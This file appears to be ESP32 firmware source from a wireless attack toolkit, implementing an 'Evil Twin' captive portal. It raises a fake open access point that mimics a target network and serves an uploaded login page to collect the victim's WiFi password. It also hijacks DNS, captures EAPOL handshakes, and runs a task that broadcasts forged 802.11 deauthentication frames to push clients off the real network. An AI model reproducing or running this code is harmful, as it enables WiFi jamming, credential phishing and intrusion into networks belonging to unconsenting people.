                "PORTAL: asset miss path=%s heap=%lu largest=%lu\n",
                path.c_str(),
                static_cast<unsigned long>(ESP.getFreeHeap()),
                static_cast<unsigned long>(ESP.getMaxAllocHeap()));
            request->send(404, "text/plain", "Not found");
            return;
        }
        // Existing routes render content directly. Unknown non-asset paths
        // enter the normal captive-portal flow through an HTTP redirect, but
        // arbitrary unknown POST bodies are not treated as credentials.
        emitClientSeen(request, "forced route");
        request->redirect("/");
    });
}

void PortalManager::deauthTaskFn(void* pv) {
    auto* self = (PortalManager*)pv;
    // START_PORTAL has already returned to the host by this point. Notify is
    // used even during the grace period so stop remains prompt.
    const bool stopDuringGrace =
        ulTaskNotifyTake(pdTRUE, pdMS_TO_TICKS(DEAUTH_START_GRACE_MS)) > 0;

    uint8_t frame[26] = {0xC0,0x00,0x00,0x00,0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,7};
    memcpy(frame+10, self->_targetBssid, 6);
    memcpy(frame+16, self->_targetBssid, 6);

    uint16_t seq = 0x0010;
    bool stationPauseLogged = false;
    while (!stopDuringGrace && self->_running) {
        // Never deauth while a station is associated to our Evil Twin AP.
        // The forced-reconnect burst is only needed while the victim is still
        // on the real target; once it connects here, continued broadcast
        // deauth traffic can knock the operator/victim back off the SoftAP.
        if (WiFi.softAPgetStationNum() > 0) {
            if (!stationPauseLogged) {
                stationPauseLogged = true;
                NRSUITE_DEBUG_PRINTLN("PORTAL: deauth paused while station is associated");
            }
            if (ulTaskNotifyTake(pdTRUE, pdMS_TO_TICKS(750)) > 0) break;
            continue;
        }
        stationPauseLogged = false;
        // Once a complete M1/M2 pair is committed, stop forcing reconnects so
        // the Evil Twin AP remains stable for the operator to reconnect.
#if NRSUITE_ENABLE_REMOTE_CAPTURE
        if (remoteHandshakeCapture.status().handshakeReady) break;
#endif

        for (int i=0; i<10; i++) {
            if (WiFi.softAPgetStationNum() > 0) break;
            frame[22] = seq&0xFF; frame[23]=(seq>>8)&0xFF;
            esp_wifi_80211_tx(WIFI_IF_AP, frame, 26, true);
            seq += 0x0010;
            delay(10);
        }
        if (ulTaskNotifyTake(pdTRUE, pdMS_TO_TICKS(DEAUTH_BURST_PAUSE_MS)) > 0) {
            break;
        }
    }
    if (self->_deauthTaskExit) xSemaphoreGive(self->_deauthTaskExit);
    // The task never deletes itself. stopDeauthTask() is the single owner of
    // vTaskDelete(), and it only returns after this task has signalled exit.
    vTaskSuspend(NULL);
}

void PortalManager::stopDeauthTask() {
    if (!_deauthTaskHandle) return;
    xTaskNotifyGive(_deauthTaskHandle);
    if (_deauthTaskExit) {
        if (xSemaphoreTake(_deauthTaskExit, pdMS_TO_TICKS(1500)) != pdTRUE) {
            NRSUITE_DEBUG_PRINTLN("PORTAL: deauth task stop timed out");
        }
    }
    // Safe because the task never self-deletes. If the timeout above fired we
    // still own the only delete; the task's remaining work is bounded to a
    // 100 ms deauth burst plus the notification wait.
    vTaskDelete(_deauthTaskHandle);
    _deauthTaskHandle = nullptr;
}

// portal.cpp
bool PortalManager::start(const char* ssid, uint8_t channel, const uint8_t* targetBssid,
                          bool showNotice, String* error, bool dnsHijackEnabled,
                          uint16_t idleKickSeconds) {
    // Always clean up a previous runtime, but preserve an upload lease that
    // the remote flow just established so start() does not remount FFat.
    stopInternal(false);
    _showNotice = showNotice;
    _idleKickSeconds = portal_visitor::normalizeIdleKickSeconds(idleKickSeconds);
    resetVisitorState();

    NRSUITE_DEBUG_PRINTF(
        "PORTAL: start ssid='%s' channel=%u notice=%s heap=%lu\n",
        ssid ? ssid : "",
        (unsigned)channel,
        showNotice ? "on" : "off",
        (unsigned long)ESP.getFreeHeap()
    );

    // Mount the backing filesystem before bringing up the AP. If this fails,
    // no AP/server can be left half-started.
    if (!mountPortalStorage()) {
        if (error) *error = "portal storage mount failed";
        NRSUITE_DEBUG_PRINTLN("PORTAL: storage mount failed before AP start");
        cleanupFailedStart();
        return false;
    }
    NRSUITE_DEBUG_PRINTLN("PORTAL: storage mounted");

    // USB uploads may complete before START_PORTAL. Runtime stop() must not
    // discard the in-memory completion state, and the fixed file must still be
    // present after the storage remount. Rehydrate its actual size and fail
    // closed if no complete template is available.
    if (!_htmlComplete) {
        if (error) *error = "portal HTML incomplete";
        NRSUITE_DEBUG_PRINTLN("PORTAL: HTML upload is incomplete");
        cleanupFailedStart();
        return false;
    }
    if (_htmlExpected == 0) {
        if (error) *error = "portal HTML expected size missing";
        NRSUITE_DEBUG_PRINTLN("PORTAL: HTML expected size is missing");
        cleanupFailedStart();
        return false;
    }
    {
        StorageGuard guard;
        if (!guard.locked()) {
            if (error) *error = "portal storage lock failed";
            cleanupFailedStart();
            return false;
        }
        File storedHtml = StorageFs::instance().fs().open(PORTAL_HTML_PATH, FILE_READ);
        const size_t storedLen = storedHtml ? storedHtml.size() : 0;
        if (storedHtml) storedHtml.close();
        if (storedLen == 0) {
            _htmlLen = 0;
            _htmlExpected = 0;
            _htmlComplete = false;
            if (error) *error = "portal HTML file missing after remount";
            NRSUITE_DEBUG_PRINTLN("PORTAL: HTML file missing after storage mount");
            cleanupFailedStart();
            return false;
        }
        if (storedLen > PORTAL_HTML_MAX_BYTES + PORTAL_HTML_TAIL_ALLOWANCE) {
            _htmlLen = 0;
            _htmlExpected = 0;
            _htmlComplete = false;
            if (error) *error = "portal HTML file too large after remount";
            NRSUITE_DEBUG_PRINTLN("PORTAL: stored HTML exceeds firmware limit after storage mount");
            cleanupFailedStart();
            return false;
        }
        _htmlLen = storedLen;
        NRSUITE_DEBUG_PRINTF("PORTAL: HTML ready after remount, stored=%u expected=%u\n",
                             (unsigned)_htmlLen, (unsigned)_htmlExpected);
    }

    // Keep the radio in APSTA mode. Do not cycle through STA mode here: on
    // Arduino-ESP32 that can create a visible default open ESP_XXXXXX SoftAP
    // and leaves the next softAP() call racing the previous DHCP/AP teardown.
    if (WiFi.getMode() != WIFI_MODE_APSTA) {
        WiFi.mode(WIFI_MODE_APSTA);
        delay(PORTAL_AP_RESET_SETTLE_MS);
    }

    bool apReady = false;
    esp_err_t err = ESP_OK;
    for (uint8_t attempt = 1; attempt <= PORTAL_AP_START_ATTEMPTS; ++attempt) {
        NRSUITE_DEBUG_PRINTF("PORTAL: softAP start attempt %u/%u\n",
                      (unsigned)attempt, (unsigned)PORTAL_AP_START_ATTEMPTS);
        WiFi.softAPdisconnect(true);
        delay(PORTAL_AP_RESET_SETTLE_MS);

        // Be explicit: classic ESP32 SoftAP supports multiple stations, but
        // keep the limit fixed rather than relying on framework defaults.
        constexpr uint8_t PORTAL_AP_MAX_CONNECTIONS = 4;
        const bool apOk = WiFi.softAP(
            ssid, nullptr, channel, 0, PORTAL_AP_MAX_CONNECTIONS);
        if (!apOk) {
            NRSUITE_DEBUG_PRINTLN("PORTAL: WiFi.softAP returned false");
            if (attempt < PORTAL_AP_START_ATTEMPTS) {
                delay(PORTAL_AP_RETRY_SETTLE_MS);
                continue;
            }
            break;
        }
        _apStarted = true;

        const IPAddress portalIp(192, 168, 4, 1);
        const bool cfgOk = WiFi.softAPConfig(
            portalIp,
            portalIp,
            IPAddress(255, 255, 255, 0),
            IPAddress(192, 168, 4, 2),
            portalIp
        );
        if (!cfgOk) {
            NRSUITE_DEBUG_PRINTLN("PORTAL: WiFi.softAPConfig failed");
            _apStarted = false;
            WiFi.softAPdisconnect(true);
            if (attempt < PORTAL_AP_START_ATTEMPTS) {
                delay(PORTAL_AP_RETRY_SETTLE_MS);
                continue;
            }
            break;
        }

        // Advertise the portal as the DHCP captive-portal URI and as the
        // primary DNS resolver. This covers clients that honour DHCP options;
        // the promiscuous DNS hook below covers clients with a manual resolver.
        #if ESP_IDF_VERSION >= ESP_IDF_VERSION_VAL(5, 4, 2)
        if (!WiFi.AP.enableDhcpCaptivePortal()) {
            NRSUITE_DEBUG_PRINTLN("PORTAL: DHCP captive-portal URI option failed");
        }
        #endif

        wifi_config_t cfg{};
        err = esp_wifi_get_config(WIFI_IF_AP, &cfg);
        if (err == ESP_OK) {
            const size_t expectedSsidLen = strlen(ssid);
            const size_t configuredSsidLen = cfg.ap.ssid_len;
            const bool ssidMatches =
                configuredSsidLen == expectedSsidLen &&
                configuredSsidLen <= sizeof(cfg.ap.ssid) &&
                memcmp(cfg.ap.ssid, ssid, configuredSsidLen) == 0;
            if (!ssidMatches) {
                NRSUITE_DEBUG_PRINTF(
                    "PORTAL: softAP reported success but configured SSID length=%u "
                    "does not match requested length=%u\n",
                    (unsigned)configuredSsidLen,
                    (unsigned)expectedSsidLen
                );
                err = ESP_ERR_INVALID_STATE;
            } else {
                cfg.ap.channel = channel;
                cfg.ap.max_connection = PORTAL_AP_MAX_CONNECTIONS;
                err = esp_wifi_set_config(WIFI_IF_AP, &cfg);
            }
        }
        if (err != ESP_OK) {
            NRSUITE_DEBUG_PRINTF("PORTAL: AP channel config failed: %s (%d)\n",
                          esp_err_to_name(err), (int)err);
            _apStarted = false;
            WiFi.softAPdisconnect(true);
            if (attempt < PORTAL_AP_START_ATTEMPTS) {
                delay(PORTAL_AP_RETRY_SETTLE_MS);
                continue;
            }
            break;
        }

        err = esp_wifi_start();
        if (err != ESP_OK && err != ESP_ERR_WIFI_STATE) {
            NRSUITE_DEBUG_PRINTF("PORTAL: esp_wifi_start failed: %s (%d)\n",
                          esp_err_to_name(err), (int)err);
            _apStarted = false;
            WiFi.softAPdisconnect(true);
            if (attempt < PORTAL_AP_START_ATTEMPTS) {
                delay(PORTAL_AP_RETRY_SETTLE_MS);
                continue;
            }
            break;
        }

        const bool dhcpOk = ensurePortalDhcpStarted();
        apReady = dhcpOk && WiFi.softAPIP() == portalIp;
        NRSUITE_DEBUG_PRINTF(
            "PORTAL: softAP up ssid='%s' ip=%s dhcp=%s\n",
            ssid,
            WiFi.softAPIP().toString().c_str(),
            dhcpOk ? "ok" : "fail");
        if (apReady) break;

        _apStarted = false;
        WiFi.softAPdisconnect(true);
        if (attempt < PORTAL_AP_START_ATTEMPTS) {
            delay(PORTAL_AP_RETRY_SETTLE_MS);
            continue;
        }
        break;
    }

    if (!apReady) {
        if (error) {
            *error = "softAP creation failed after retries";
            if (err != ESP_OK) {
                *error += ": ";
                *error += esp_err_to_name(err);
            }
        }
        NRSUITE_DEBUG_PRINTLN("PORTAL: softAP could not be brought up cleanly");
        cleanupFailedStart();
        return false;
    }
    delay(PORTAL_AP_START_SETTLE_MS);

    bool runtimeReady = false;
    for (uint8_t attempt = 1; attempt <= PORTAL_RUNTIME_INIT_ATTEMPTS; ++attempt) {
        NRSUITE_DEBUG_PRINTF("PORTAL: HTTP/DNS init attempt %u/%u\n",
                      (unsigned)attempt, (unsigned)PORTAL_RUNTIME_INIT_ATTEMPTS);
        if (!setupHttpServer(error)) {
            teardownServerAndDns();
            delay(PORTAL_AP_RESET_SETTLE_MS);
            continue;
        }
        if (!setupDNSSpoof()) {
            if (error) *error = "DNS server start failed";
            NRSUITE_DEBUG_PRINTLN("PORTAL: DNS server start failed");
            teardownServerAndDns();
            delay(PORTAL_AP_RESET_SETTLE_MS);
            continue;
        }
        runtimeReady = true;
        NRSUITE_DEBUG_PRINTLN("PORTAL: HTTP and DNS servers started");
        break;
    }

    if (!runtimeReady) {
        if (error && error->isEmpty()) *error = "HTTP/DNS server init failed";
        cleanupFailedStart();
        return false;
    }

    _running = true;
    _portalChannel = channel;
    _lastStationCount = 0;
    _lastStationCountPollMs = millis();
    if (dnsHijackEnabled) {
        Sniffer::instance()->setDnsHijack(true, WiFi.softAPIP());
    }
    const bool include5ghz = channel > 14;
    if (targetBssid) {
        memcpy(_targetBssid, targetBssid, 6);
        _hasTarget = true;
        if (_apiCapture) {
            // Remote Evil Twin is attach-only for handshakes. The remote API
            // supplies a previously downloaded handshake_id and must not
            // allocate the capture queue/worker while the portal is running.
            Sniffer::instance()->setEapolFilter(false);
            Sniffer::instance()->setDnsHijack(false);
        } else {
            // USB Evil Twin restores the v1 behavior: capture EAPOL frames
            // from the target BSSID while the portal/deauth task operates.
            // Android consumes the PCAP stream, verifies the submitted
            // password, and then sends STOP_PORTAL; stopInternal() releases
            // the sniffer queues and storage lease.
            Sniffer::instance()->setDnsHijack(false);
            Sniffer::instance()->setEapolFilter(true, targetBssid);
            _snifferStarted = Sniffer::instance()->startFixed(channel, include5ghz);
            if (!_snifferStarted) {
                if (error) *error = "capture start failed";
                NRSUITE_DEBUG_PRINTLN("PORTAL: EAPOL capture start failed");
                cleanupFailedStart();
                return false;
            }
        }
        if (!_deauthTaskExit) {
            _deauthTaskExit = xSemaphoreCreateBinary();
        }
        if (_deauthTaskExit) {
            while (xSemaphoreTake(_deauthTaskExit, 0) == pdTRUE) {}
        }
        if (xTaskCreate(deauthTaskFn, "DeauthTask", 4096, this, 1, &_deauthTaskHandle) != pdPASS) {
            _deauthTaskHandle = nullptr;
            if (error) *error = "deauth task start failed";
            NRSUITE_DEBUG_PRINTLN("PORTAL: deauth task start failed");
            cleanupFailedStart();
            return false;
        }
    } else if (dnsHijackEnabled) {
        _snifferStarted = Sniffer::instance()->startDnsHijack(channel, include5ghz);
    }
    if (dnsHijackEnabled && !_snifferStarted) {
        // lwIP's wildcard DNS server still works for DHCP-configured clients;
        // custom-resolver interception is best-effort and must not block the AP.
        Sniffer::instance()->setDnsHijack(false);
        NRSUITE_DEBUG_PRINTLN("PORTAL: custom-DNS interception unavailable");
    }
    NRSUITE_DEBUG_PRINTF("PORTAL: started successfully, heap=%lu\n",
                  (unsigned long)ESP.getFreeHeap());
    return true;
}

bool PortalManager::setHtmlChunk(const uint8_t* data, size_t len, bool isLast,
                                size_t offset, bool hasOffset) {
    StorageGuard guard;
    if (!guard.locked()) return false;
    if (data && len > 0) {
        if (!_htmlFile) return false;
        const size_t writeOffset = hasOffset ? offset : _htmlLen;

        // Offset mode is idempotent: retrying a chunk overwrites the same
        // range instead of appending it a second time. Reject gaps so a lost
        // middle chunk is reported as an error instead of producing a hole.
        if (hasOffset && writeOffset > _htmlLen) {
            return false;
        }
        if (_htmlExpected > 0 && writeOffset + len > _htmlExpected) {
            return false;
        }
        if (!_htmlFile.seek(writeOffset)) {
            return false;
        }
        const size_t written = _htmlFile.write(data, len);
        if (written != len) {
            return false;
        }
        if (writeOffset + len > _htmlLen) {
            _htmlLen = writeOffset + len;
        }
    }

    if (isLast) {
        if (!_htmlFile) {
            return _htmlExpected == 0;
        }

        // Append closing tags when the user supplied a fragment.
        bool hasClose = false;
        if (_htmlLen >= 7) {
            char tail[8] = {0};
            if (_htmlFile.seek(_htmlLen - 7)) {
                const size_t read = _htmlFile.read((uint8_t*)tail, 7);
                tail[read] = '\0';
                hasClose = (read == 7 && strncasecmp(tail, "</html>", 7) == 0);
            }
        }
        if (!hasClose) {
            const char* suffix = "</body></html>";
            const size_t slen = strlen(suffix);
            if (!_htmlFile.seek(_htmlLen)) return false;
            if (_htmlFile.write((const uint8_t*)suffix, slen) != slen) return false;
            _htmlLen += slen;
        }

        // A final chunk is only complete when the declared payload arrived.
        if (_htmlExpected > 0 && _htmlLen < _htmlExpected) {
            return false;
        }

        _htmlFile.close();
        _htmlComplete = true;
        // Remote uploads immediately hand off to portal.start(), which may run
        // an Evil Twin capture write before opening the AP. Keep this lease
        // across that handoff to avoid a fragile unmount/remount cycle on S3.
        // Local USB uploads release as soon as the file is durable.
        if (!_running && !_remoteUploadStorageHold) unmountPortalStorage();

        JsonDocument dbg;
        dbg["type"] = "html_complete";
        dbg["size"] = _htmlLen;
        dbg["expected"] = _htmlExpected;
        if (_proto) {
            if (!_apiCapture) _proto->sendEvent("debug", dbg);
        }
    }

    return true;
}

bool PortalManager::prepareStorageForStart() {
    // Acquire and retain the storage lease before the caller is told the start
    // request was accepted. This prevents the remote start from returning 202
    // and then failing later with an invisible/asynchronous mount error.
    return mountPortalStorage();
}

bool PortalManager::resetHtml(size_t expectedSize) {
    StorageGuard guard;
    if (!guard.locked()) return false;
    if (_htmlFile) _htmlFile.close();
    _htmlLen = 0;
    _htmlExpected = 0;
    _htmlComplete = false;
    copyBounded(_htmlLastError, sizeof(_htmlLastError), "ok");

    if (expectedSize == 0) {
        _remoteUploadStorageHold = false;
        if (!_running) unmountPortalStorage();
        return true;
    }
    if (expectedSize > PORTAL_HTML_MAX_BYTES) {
        copyBounded(_htmlLastError, sizeof(_htmlLastError), "html_size_invalid");
        return false;
    }
    if (!mountPortalStorage()) {
        copyBounded(_htmlLastError, sizeof(_htmlLastError), "storage_mount_failed");
        NRSUITE_DEBUG_PRINTLN("PORTAL: template reset storage mount failed");
        return false;
    }
    StorageFs::instance().fs().mkdir("/portal");
    _htmlFile = StorageFs::instance().fs().open(PORTAL_HTML_PATH, FILE_WRITE);
    if (!_htmlFile) {
        // Recover from a stale file handle left by an interrupted portal HTTP
        // response. Removing the fixed template is safe: this is the explicit
        // reset path for the next upload.
        copyBounded(_htmlLastError, sizeof(_htmlLastError), "html_open_failed");
        NRSUITE_DEBUG_PRINTLN("PORTAL: template open failed; retrying after remove");
        StorageFs::instance().fs().remove(PORTAL_HTML_PATH);
        delay(50);
        _htmlFile = StorageFs::instance().fs().open(PORTAL_HTML_PATH, FILE_WRITE);
        if (!_htmlFile) {
            NRSUITE_DEBUG_PRINTLN("PORTAL: template open retry failed");
            return false;
        }
    }
    _htmlExpected = expectedSize;
    copyBounded(_htmlLastError, sizeof(_htmlLastError), "ok");
    return true;
}

void PortalManager::update() {
    // ESP32's DNSServer is AsyncUDP-backed; processNextRequest() is a
    // compatibility no-op. Keep it for API compatibility, then report SoftAP
    // station-count changes so the app can show the real Evil Twin client count.
    if (_running && _dnsServer) _dnsServer->processNextRequest();
    if (!_running || !_apStarted) return;

    const uint32_t now = millis();
    if (now - _lastStationCountPollMs < STATION_COUNT_POLL_INTERVAL_MS) return;
    _lastStationCountPollMs = now;

    // The portal AP owns the channel. If a background mesh/detector path ever
    // changes it, restore the AP channel before clients time out.
    if (_portalChannel != 0) {
        uint8_t primaryChannel = 0;
        wifi_second_chan_t secondChannel = WIFI_SECOND_CHAN_NONE;
        if (esp_wifi_get_channel(&primaryChannel, &secondChannel) == ESP_OK &&
            primaryChannel != _portalChannel) {
            NRSUITE_DEBUG_PRINTF(
                "PORTAL: channel drift %u -> %u, restoring %u\n",
                (unsigned)_portalChannel,
                (unsigned)primaryChannel,
                (unsigned)_portalChannel
            );
            esp_wifi_set_channel(_portalChannel, WIFI_SECOND_CHAN_NONE);
        }
    }

    syncVisitorsFromAp(now);
    kickIdleVisitors(now);

    const uint8_t count = WiFi.softAPgetStationNum();
    if (count == _lastStationCount) return;
    _lastStationCount = count;
    NRSUITE_DEBUG_PRINTF("PORTAL: station count=%u\n", (unsigned)count);

    JsonDocument event;
    event["type"] = "portal_sta_count";
    event["clients"] = count;
    event["timestamp"] = now;
    recordApiEvent("portal_sta_count", event);
    if (_proto && !_apiCapture) _proto->sendEvent("portal_sta_count", event);
}

void PortalManager::stop() {
    stopInternal(true);
}

void PortalManager::stopInternal(bool releaseStorage) {
    const bool hadRuntime =
        _running || _deauthTaskHandle != nullptr || _apStarted;
    _running = false;
    _showNotice = true;
    _loginAttempts = 0;
    _hasTarget = false;
    _lastStationCount = 0;
    _lastStationCountPollMs = 0;
    stopDeauthTask();
    Sniffer::instance()->setDnsHijack(false);
    if (_snifferStarted) {
        Sniffer::instance()->stop();
        _snifferStarted = false;
    }
    Sniffer::instance()->releaseCaptureQueues();
    teardownServerAndDns();

    // Only tear down the AP if this portal owned it. stopAllModules() calls
    // stop() before every radio module; touching the AP unconditionally would
    // clobber the always-on hidden helper AP used by TX-only modules.
    if (_apStarted || hadRuntime) {
        _apStarted = false;
        WiFi.softAPdisconnect(true);
        delay(PORTAL_AP_RESET_SETTLE_MS);
        restoreIdleAp();
    }

    if (_htmlFile) _htmlFile.close();
    if (releaseStorage) {
        // The upload -> start handoff is complete once the portal stops. Do not
        // retain the FFat/VFS mount while the Remote API is idle: it consumes
        // heap and contiguous memory needed by the next portal/capture session.
        _remoteUploadStorageHold = false;
        unmountPortalStorage();
    }
    // Preserve the uploaded-template completion state until resetHtml() is
    // called by the next upload. The backing file persists across remounts.
    if (hadRuntime) {
        NRSUITE_DEBUG_PRINTF("PORTAL: stopped, AP reset/settled, heap=%lu\n",
                      (unsigned long)ESP.getFreeHeap());
    }
}
